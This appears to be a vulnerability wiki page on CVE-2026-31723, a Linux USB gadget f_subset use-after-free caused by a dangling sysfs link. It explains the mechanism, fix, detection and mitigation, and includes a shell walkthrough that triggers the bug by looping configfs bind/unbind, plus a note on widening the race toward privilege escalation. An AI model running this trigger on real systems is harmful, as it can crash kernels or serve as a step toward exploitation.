# USB gadget dangling sysfs link (CVE-2026-31723)

> A USB gadget `f_subset` network device can outlive its sysfs parent, leaving a dangling sysfs symlink whose later traversal references freed memory â€” a lifetime/use-after-free bug class in the gadget subsystem.

## Mechanism

USB gadget functions are assembled through configfs, and the network-class functions (`f_subset`/`u_ether`, `f_ecm`, `f_eem`, `f_ncm`, `rndis`) register a `struct net_device` and expose it through sysfs. The directory hierarchy and the symlinks between the configfs gadget node and the net device's sysfs directory have **independent lifetimes** from the underlying `net_device` object.

!!! note
    The invariant that was violated: every sysfs symlink must be removed *before* the object it points at is freed. In CVE-2026-31723 the `net_device` created by `f_subset` could be torn down (on gadget unbind / disconnect) while the sysfs symlink pointing into its directory was **not** removed in the unbind path. The link is now *dangling*: it names a directory whose backing object has been freed. A subsequent traversal of that symlink follows a reference into freed memory â€” the textbook precondition for a use-after-free.

The fix (per NVD: *"usb: gadget: f_subset: Fix net_device lifecycle with device_move"*) reworks the device lifecycle so the net device is properly `device_move`'d / unregistered in lockstep with its sysfs links, adding the missing `sysfs_remove_link()` on the unbind path and guarding the creation path against duplicate links across bind/unbind cycles.

!!! warning
    This is one of a *cluster* of sibling bugs â€” CVE-2026-31722 (RNDIS), CVE-2026-31724 (f_eem), CVE-2026-31725, CVE-2026-43421 (f_ncm net_device lifetime) â€” all the same "net_device outlives its sysfs/gadget parent" pattern in different gadget functions. Treat it as a bug *class*, not a single bug. Compare with the broader [USB descriptor parsing bug class](usb-descriptor-parsing-bug-class.md).

The CVE is rated CVSS 3.1 Base 5.5 (Medium), vector `AV:L/AC:L/PR:L/UI:N/S:U/C:N/I:N/A:H` â€” local, low-complexity, availability impact (panic/DoS), with use-after-free / privilege-escalation potential under specific conditions.

## Walkthrough

The trigger requires the ability to configure gadgets via configfs (`CONFIGFS_GADGET`, typically root or a delegated namespace) and exercise repeated bind/unbind cycles on a `subset`/`geth` function.

```sh
# 1. Mount configfs and create a gadget
mount -t configfs none /sys/kernel/config
cd /sys/kernel/config/usb_gadget
mkdir g1 && cd g1
echo 0x1d6b > idVendor ; echo 0x0104 > idProduct

# 2. Create a CDC Subset (geth) function â€” this registers a net_device
mkdir functions/geth.0          # f_subset
mkdir configs/c.1
ln -s functions/geth.0 configs/c.1/      # link function into config (sysfs link created)
```

Binding and then unbinding the gadget exercises the vulnerable path:

```sh
# 3. Bind: net_device registered, sysfs links established
ls /sys/class/net/                       # usbX appears
echo "dummy_udc.0" > UDC                  # bind to a UDC

# 4. Unbind: on a vulnerable kernel the symlink is NOT torn down with the netdev
echo "" > UDC                             # unbind -> net_device torn down

# 5. Repeat bind/unbind in a loop; the stale link now references freed state
for i in $(seq 1 100); do
        echo "dummy_udc.0" > UDC; echo "" > UDC
done
```

Expected on a vulnerable kernel: `dmesg` shows a `sysfs: cannot create duplicate filename` / list_add corruption warning, a KASAN use-after-free report referencing `device_del`/`sysfs_remove_link` in the gadget unbind path, or a kernel panic â€” depending on whether the dangling link is recreated or traversed. On a patched kernel the link is removed cleanly on unbind and the loop is benign.

??? example "Why a "harmless" symlink bug is exploitable"
    A dangling sysfs link is not just cosmetic: traversing it can dereference a freed `kobject`, and the bind/unbind race can be widened (e.g. with [userfaultfd race-window widening](userfaultfd-race-window-widening.md)) to land a controlled object in the freed slot â€” turning DoS into a [use-after-free](../primitive/use-after-free.md) primitive.

## Detection

Repeated configfs gadget `UDC` write toggles (bind/unbind churn) on `geth`/`subset`/`ncm` functions are an unusual workload outside of legitimate gadget bring-up. KASAN / `slub_debug=FZP` surfaces the UAF immediately in CI/fuzzing. Monitoring `dmesg` for `sysfs: cannot create duplicate filename` on `/sys/class/net` entries flags the dangling-link condition.

## Mitigation

- Apply the stable fixes (commits `06524cd1â€¦`, `70707ce6â€¦`, `9cbc4f10â€¦`, `fde29916â€¦`); backported across the 6.12/6.18/6.19 stable lines.
- Do not expose configfs gadget configuration to untrusted users/namespaces; restrict `CONFIG_USB_CONFIGFS` access.
- Build with `CONFIG_KASAN` in test kernels to catch the lifetime bug before it ships.

## References

- [CVE-2026-31723 â€” NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-31723)
- [git.kernel.org stable fix 06524cd1c9011bee141a87e43ab878641ed3652b](https://git.kernel.org/stable/c/06524cd1c9011bee141a87e43ab878641ed3652b)
- [git.kernel.org stable fix fde29916e4cc736c4ca6c78f331e12b2c73ccafd](https://git.kernel.org/stable/c/fde29916e4cc736c4ca6c78f331e12b2c73ccafd)
